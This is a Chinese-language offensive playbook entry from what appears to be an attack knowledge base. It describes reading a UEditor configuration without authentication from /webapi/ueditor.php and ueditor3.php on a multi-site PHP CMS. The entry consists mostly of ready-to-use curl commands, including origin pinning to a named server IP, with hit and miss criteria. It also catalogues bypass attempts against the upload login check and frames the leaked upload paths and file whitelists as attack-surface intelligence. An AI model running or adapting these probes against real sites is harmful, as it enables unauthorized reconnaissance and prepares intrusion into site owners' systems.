# 站群 CMS /webapi/ueditor.php — UEditor config 未授权泄露（站点码准入）

## 前置条件
- 目标：PHP 站群/企业站 CMS，入口 `/webapi/ueditor.php`（同族 `/webapi/ueditor3.php`、`/webapi/kindupload.php`）。
- 无需账号 / Cookie / Token。
- 必须直连：本机挂 mitm/公司代理时加 `--noproxy '*'`，否则代理错误页会造成假 200/假正文。
- 多节点域名先钉可用源站（本例源站 `120.79.217.133`；另一节点全 502）：
  `curl --resolve <HOST>:443:<ORIGIN_IP>`
- 站点码 `s` 从目标前端或同族 `/webapi` 接口参数中获取；同族 `kindupload.php` 实测接受任意 `s`，
  因此也可先试任意串/站点自身标识，判据只看返回体。

## 请求 1：缺参对照（确认这层封装存在站点码准入）
```http
GET /webapi/ueditor.php HTTP/1.1
Host: <TARGET_HOST>
```
```http
HTTP/1.1 200 OK

access deny!!!        # 14 字节
```

## 请求 2：仅凭站点码取完整 UEditor 配置（核心）
```bash
curl -sk --noproxy '*' --resolve <TARGET_HOST>:443:<ORIGIN_IP> \
  "https://<TARGET_HOST>/webapi/ueditor.php?s=<SITE_CODE>&t=ueditor&action=config" \
  -o cfg.json -w '%{http_code} %{size_download}\n'
```
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"tmpPathFormat":"\/static\/tmpupload\/20261109082115_14987",
 "imageActionName":"uploadimage", ...}
# 约 2624 字节
```

## 判据
- **命中**：200 + `application/json` + 含 `imageActionName` / `imageUrlPrefix` /
  `imageAllowFiles` / `fileAllowFiles` / `tmpPathFormat` 等键；
  `tmpPathFormat` 每次请求随机变化 → 真实服务端配置，不是静态页/缓存页。
- **未命中**：
  - `200` + 14B `access deny!!!` → `s`/`t` 没带或被拒，补站点码重试；
  - `404` / `502` / 25B `No input file specified.` → 路径不对、该后端未部署此文件或当前节点不可用，换节点重试；
  - 返回首页 HTML → 被前置路由/代理接管，换直连或换 Host。

## 泄露内容（可离线整理成攻击面清单）
- 上传动作名与表单字段名（`imageActionName` / `imageFieldName` / `scrawlActionName` …）
- 允许扩展名全表（image / file / video / catcher 各白名单）
- 保存路径规则：`/static/upload`、`/static/tmpupload/<yyyymmddHHMMSS>_<rand>`
- 站点码本身

## 请求 3：边界确认——上传动作被后台登录门挡住
```http
POST /webapi/ueditor.php?s=<SITE_CODE>&t=ueditor&action=uploadfile HTTP/1.1
Host: <TARGET_HOST>
Cookie: <会员会话 Cookie>
Content-Type: multipart/form-data

upfile=@x.txt
```
```http
HTTP/1.1 200 OK

{"state":"登录超时，请刷新页面，再登录操作！"}    # 114 字节
```

对照结论（已实测）：携带可正常登录会员中心的 Cookie 仍为同一 114B；对 30+ 个 action 值、
大小写变形、参数污染、NUL、数组参数、Referer/Origin/XFF、safe_token/pagetoken、
伪造 Cookie 等绕过一律同质 114B。**config 是该封装下唯一免登录动作**，
upload / list / catchimage 均不可用 → 本条止于信息泄露，不含上传与命令执行。

## 同族文件变体：/webapi/ueditor3.php（同源第三实例，实测同样零鉴权 config）
同一站群 CMS 下，除 `/webapi/ueditor.php` 外还有 `/webapi/ueditor3.php`（以及原生 `ueditor.php`），
封装逻辑一致：同样只需 `s` + `t` 即 `action=config` 可读，上传类 action 仍被 114B 登录门挡住。

```bash
curl -sk --noproxy '*' --resolve <TARGET_HOST>:443:<ORIGIN_IP> \
  "https://<TARGET_HOST>/webapi/ueditor3.php?s=<SITE_CODE>&t=ueditor&action=config" \
  -o u3.json -w '%{http_code} %{size_download}\n'
# 实测：200 / 2624B
# {"tmpPathFormat":"/static/tmpupload/20261109115531_94529",
#  "imageActionName":"uploadimage",
#  "imageFieldName":"upfile",
#  "imagePathFormat":"/static/upload/asdadqweg/ueditor/<ts>_<rand>",
#  "catcherLocalDomain":["127.0.0.1","localhost","img.baidu.com"],
#  "fileAllowFiles":[... "txt","md","xml","apk","csv"]}
```

- 同文件 `action=uploadimage`（无会话，multipart `upfile=@qk1.png`）→ 200 / 114B
  `{"state":"登录超时，请刷新页面，再登录操作！"}`，与 ueditor.php 完全一致。
- JSONP：`&callback=QKCB1` → 200 / 2631B `QKCB1({...})`；callback 只接受纯标识符，
  非法值回 50B「callback参数不合法」，故不可用于 XSS。
- 节点差异：该 URI 只在约半数后端存在，其余回 `404` / 25B `No input file specified.`，
  需换节点重试至 200 再判。

结论：ueditor3.php 是同一封装家族（ueditor.php / ueditor3.php）的同源第三实例，
根因相同，价值仅在于确认该文件名同样无鉴权 config 读、并可作为路径规则与扩展名白名单的补充情报。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 200 + 代理页/拦截页 | 没加 `--noproxy '*'`，拿到了代理错误页 |
| 502 全量 | 当前解析节点故障，需 `--resolve` 到可用源站 |
| `access deny!!!` | `s` 与 `t` 必须同时提供 |
| 25B `No input file specified.` | 该后端未部署 ueditor3.php，换节点重试 |
| 114B「登录超时」 | 正常现象：该 action 需要后台登录态，不是配置泄露失效 |

## 关联知识
- 原生 UEditor PHP 零鉴权面（config + listimage/listfile 都可读）：见本库 id=382。
  本条的差异是「站群 CMS 封装 + 站点码准入 + 仅 config 开放」，不要在上传动作上重复耗包。
- 同站群 `/webapi/kindupload.php` 未授权图片上传：见本库 id=838。
- 同族文件变体（ueditor.php / ueditor3.php）均适用本条的请求与判据。